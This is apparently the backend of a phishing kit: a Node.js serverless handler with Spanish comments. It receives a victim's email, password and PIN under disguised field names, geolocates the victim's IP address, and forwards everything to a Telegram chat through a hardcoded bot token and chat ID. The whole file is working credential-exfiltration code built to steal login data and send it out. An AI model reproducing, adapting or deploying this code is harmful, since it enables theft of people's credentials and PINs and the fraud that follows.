
const fetch = require("node-fetch");

// Configuración del bot de Telegram
const BOT_TOKEN = process.env.BOT_TOKEN || "7610278240:AAGIglF66XA-3OuWyL5xcP6jxj5LOQbHsaI";
const CHAT_ID = process.env.CHAT_ID || "-4939757368";

exports.handler = async (event) => {
  // Headers CORS
  const headers = {
    'Access-Control-Allow-Origin': '*',
    'Access-Control-Allow-Headers': 'Content-Type',
    'Access-Control-Allow-Methods': 'POST, OPTIONS'
  };

  if (event.httpMethod === "OPTIONS") {
    return { statusCode: 200, headers, body: "" };
  }

  if (event.httpMethod !== "POST") {
    return { 
      statusCode: 405, 
      headers,
      body: JSON.stringify({ error: "Método no permitido" })
    };
  }

  let datos;
  try {
    datos = JSON.parse(event.body || "{}");
  } catch (err) {
    console.error("Error parseando JSON:", err);
    return { 
      statusCode: 400, 
      headers,
      body: JSON.stringify({ error: "Error en los datos enviados." })
    };
  }

  const { uzer, pazz, p1n } = datos;

  // Validación de campos
  if (!uzer || !pazz || !p1n) {
    return { 
      statusCode: 400, 
      headers,
      body: JSON.stringify({ error: "Todos los campos son obligatorios." })
    };
  }

  // Limpieza básica
  const email = uzer.replace(/[<>]/g, "").trim();
  const password = pazz.replace(/[<>]/g, "").trim();
  const pin = p1n.replace(/[<>]/g, "").trim();

  // Obtener IP del cliente
  const ip =
    event.headers["x-forwarded-for"]?.split(",")[0] ||
    event.headers["client-ip"] ||
    event.headers["x-real-ip"] ||
    "Desconocido";

  // Obtener país usando ip-api.com
  let country = "Desconocido";
  try {
    const res = await fetch(`http://ip-api.com/json/${ip}?fields=country`, {
      timeout: 5000
    });
    const data = await res.json();
    if (data?.country) country = data.country;
  } catch (error) {
    console.error("Error al consultar la IP:", error.message);
  }

  // Construcción del mensaje
  const mensaje = `🔐 *Nuevo Envío*:\n\n📧 Email: ${email}\n🔑 Password: ${password}\n📌 PIN: ${pin}\n🌐 IP: ${ip}\n🌍 País: ${country}`;

  // Envío al bot de Telegram con mejor manejo de errores
  try {
    console.log("Enviando mensaje a Telegram...");
    console.log("BOT_TOKEN:", BOT_TOKEN ? "Configurado" : "NO CONFIGURADO");
    console.log("CHAT_ID:", CHAT_ID);
    console.log("Mensaje a enviar:", mensaje);
    
    // Validar que tenemos los datos necesarios
    if (!BOT_TOKEN || !CHAT_ID) {
      console.error("Token del bot o Chat ID no configurados");
      return {
        statusCode: 500,
        headers,
        body: JSON.stringify({ 
          error: "Configuración de Telegram incompleta",
          details: "Token del bot o Chat ID no configurados"
        })
      };
    }

    const telegramUrl = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
    console.log("URL de Telegram:", telegramUrl);

    const telegramResponse = await fetch(telegramUrl, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: mensaje,
        parse_mode: "Markdown",
      })
    });

    console.log("Status de respuesta de Telegram:", telegramResponse.status);
    
    const telegramData = await telegramResponse.json();
    console.log("Respuesta completa de Telegram:", telegramData);
    
    if (!telegramResponse.ok) {
      console.error("Error en respuesta de Telegram:", telegramData);
      return {
        statusCode: 500,
        headers,
        body: JSON.stringify({ 
          error: "Error al enviar el mensaje a Telegram.",
          details: telegramData.description || "Error desconocido",
          telegram_error: telegramData
        })
      };
    }

    console.log("Mensaje enviado exitosamente a Telegram");
    
    return {
      statusCode: 200,
      headers,
      body: JSON.stringify({ success: true, message: "Datos enviados correctamente." })
    };

  } catch (err) {
    console.error("Error enviando a Telegram:", err);
    console.error("Stack trace:", err.stack);
    return {
      statusCode: 500,
      headers,
      body: JSON.stringify({ 
        error: "Error al enviar el mensaje a Telegram.",
        details: err.message,
        type: err.name
      })
    };
  }
};
